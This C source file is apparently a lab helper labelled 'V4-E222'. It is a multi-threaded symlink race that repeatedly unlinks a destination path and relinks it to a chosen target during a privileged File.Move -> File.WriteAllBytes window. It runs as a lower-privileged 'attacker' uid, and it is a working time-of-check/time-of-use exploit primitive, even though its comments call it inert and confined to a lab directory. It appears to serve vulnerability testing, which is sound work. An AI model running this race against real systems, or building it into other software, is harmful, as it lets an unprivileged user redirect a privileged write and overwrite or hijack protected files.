// V4-E222 inert multi-thread same-filesystem race helper for the
// File.Move -> File.WriteAllBytes window. Runs as the lower-privileged
// attacker uid; only touches the named destination and target in a shared
// lab directory. No network, no privilege.
#define _GNU_SOURCE
#include <pthread.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

static volatile sig_atomic_t stop = 0;
static const char *dest, *target;
static unsigned long total_loops, total_made;
static pthread_mutex_t m = PTHREAD_MUTEX_INITIALIZER;

static void on_sig(int s) { (void)s; stop = 1; }

static void *worker(void *arg) {
    (void)arg;
    unsigned long loops = 0, made = 0;
    while (!stop) {
        loops++;
        unlink(dest);
        if (symlink(target, dest) == 0) made++;
    }
    pthread_mutex_lock(&m);
    total_loops += loops; total_made += made;
    pthread_mutex_unlock(&m);
    return NULL;
}

int main(int argc, char **argv) {
    if (argc < 4) { fprintf(stderr, "usage: %s <dest> <target> <threads>\n", argv[0]); return 2; }
    dest = argv[1]; target = argv[2];
    int n = atoi(argv[3]);
    if (n < 1) n = 1;
    if (n > 64) n = 64;
    signal(SIGTERM, on_sig);
    signal(SIGINT, on_sig);
    pthread_t t[64];
    for (int i = 0; i < n; i++) pthread_create(&t[i], NULL, worker, NULL);
    for (int i = 0; i < n; i++) pthread_join(t[i], NULL);
    fprintf(stderr, "E222|RACE|threads=%d|loops=%lu|made=%lu\n", n, total_loops, total_made);
    return 0;
}
